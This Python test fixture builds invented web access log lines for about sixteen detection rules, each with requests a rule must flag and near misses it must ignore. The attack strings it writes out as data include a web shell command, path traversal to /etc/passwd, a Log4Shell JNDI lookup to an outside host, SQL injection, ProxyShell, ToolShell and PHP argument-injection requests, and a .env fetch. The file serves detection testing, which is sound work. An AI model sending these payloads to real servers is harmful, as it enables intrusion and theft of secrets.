"""Access log lines for each rule over web logs: requests it must find, and the nearest ones it must
leave alone. Read by tests/backend/test_web_logs.py and by tools/parity_fixture.py. Every address
and host is invented."""

from __future__ import annotations

CLIENT = "198.51.100.7"
AGENT = "Mozilla/5.0 (X11; Linux x86_64)"


def request(
    target: str, status: int = 200, method: str = "GET", client: str = CLIENT, at: str = "12:00:00", size: int = 512, referer: str = "-", agent: str = AGENT
) -> str:
    return f'{client} - - [10/Dec/2026:{at} +0000] "{method} {target} HTTP/1.1" {status} {size} "{referer}" "{agent}"\n'


def many(n: int, target, **kw) -> str:
    return "".join(request(target(i), at=f"12:0{i // 60}:{i % 60:02}", **kw) for i in range(n))


# rule: (lines it must find, the nearest lines it must not)
CASES = {
    "shell-command": (request("/a/x.php?cmd=whoami"), request("/a/x.php?cmd=whoami", 404) + request("/list.php?cmd=refresh") + request("/search?q=whoami")),
    "shell-known-name": (request("/files/c99.php"), request("/files/c99.php", 404) + request("/seashell.php")),
    "script-in-content-folder": (
        request("/uploads/2026/logo.php"),
        request("/uploads/2026/logo.php", 404) + request("/uploads/logo.png") + request("/images/timthumb.php?src=a.png") + request("/upload.php"),
    ),
    "script-uploaded": (request("/a/x.jsp", 201, "PUT"), request("/a/x.jsp", 405, "PUT") + request("/api/item/7", 200, "PUT")),
    "path-traversal-answered": (
        request("/view?f=..%2f..%2f..%2fetc%2fpasswd"),
        request("/view?f=..%2f..%2fetc%2fpasswd", 403) + request("/docs/../index.html"),
    ),
    "exploit-probe": (many(5, lambda i: f"/?id={i}%20union%20select%201", status=404), many(4, lambda i: f"/?id={i}%20union%20select%201", status=404)),
    "sql-injection": (many(10, lambda i: f"/item?id={i}%27%20union%20select%201,2"), many(10, lambda i: f"/search?q=student+union+selection+{i}")),
    "log4shell": (request("/", agent="${jndi:ldap://203.0.113.9/a}"), request("/docs/jndi-lookup.html")),
    "exchange-proxyshell": (
        request("/autodiscover/autodiscover.json?a=x@example.test/powershell/?X=1"),
        request("/autodiscover/autodiscover.json?a=x@example.test/powershell/?X=1", 401) + request("/autodiscover/autodiscover.json?Email=x@example.test"),
    ),
    "sharepoint-toolshell": (
        request("/_layouts/15/ToolPane.aspx?DisplayMode=Edit", method="POST", referer="/_layouts/SignOut.aspx"),
        request("/_layouts/15/ToolPane.aspx?DisplayMode=Edit", method="POST", referer="https://intranet.example.test/")
        + request("/_layouts/15/spinstall0.aspx", 404),
    ),
    "php-code-execution": (
        request("/index.php?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input", method="POST"),
        request("/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", 404, "POST"),
    ),
    "secret-file-served": (request("/.env"), request("/.env", 404) + request("/environment")),
    "scan-tool": (request("/", agent="sqlmap/1.8 (https://sqlmap.org)"), request("/")),
    "missing-page-burst": (many(40, lambda i: f"/p{i}", status=404), many(60, lambda i: "/favicon.ico", status=404)),
    "login-guessing": (many(30, lambda i: "/wp-login.php", method="POST"), many(29, lambda i: "/wp-login.php", method="POST")),
    "large-archive-served": (request("/b.zip", size=80_000_000), request("/b.zip", size=80_000_000, client="10.0.0.5") + request("/b.zip", size=4_000)),
}


def rows(lines: str) -> list[dict]:
    """The lines as the parser gives them, without a case or a package around them."""
    import io

    from services.parsers import weblog

    return [weblog.normalize(raw, "web-access", i, {}) for i, raw in enumerate(weblog.records(io.StringIO(lines), "web-access", "access.log", {}))]
